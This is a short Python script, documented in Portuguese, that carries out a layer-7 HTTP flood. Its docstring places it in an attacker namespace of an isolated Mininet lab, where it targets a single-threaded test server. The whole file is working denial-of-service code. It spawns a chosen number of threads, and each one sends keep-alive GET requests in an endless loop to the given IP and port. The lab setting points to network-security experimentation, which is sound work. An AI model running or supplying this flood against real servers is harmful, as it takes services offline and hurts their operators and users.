"""Flood HTTP (camada 7) a partir do namespace do atacante. Rede Mininet isolada.

Abre varias conexoes persistentes e envia GETs em laco, saturando o servidor
HTTP de thread unica da sonda. Uso: http_flood.py <ip> <porta> <conexoes>
"""
import socket
import sys
import threading
import time


def worker(ip, port):
    req = b"GET / HTTP/1.1\r\nHost: target\r\nConnection: keep-alive\r\n\r\n"
    while True:
        s = None
        try:
            s = socket.create_connection((ip, port), timeout=2)
            while True:
                s.sendall(req)
                if not s.recv(4096):
                    break
        except Exception:
            pass
        finally:
            if s is not None:
                try:
                    s.close()
                except Exception:
                    pass


if __name__ == "__main__":
    ip, port, conns = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
    for _ in range(conns):
        threading.Thread(target=worker, args=(ip, port), daemon=True).start()
    while True:
        time.sleep(3600)
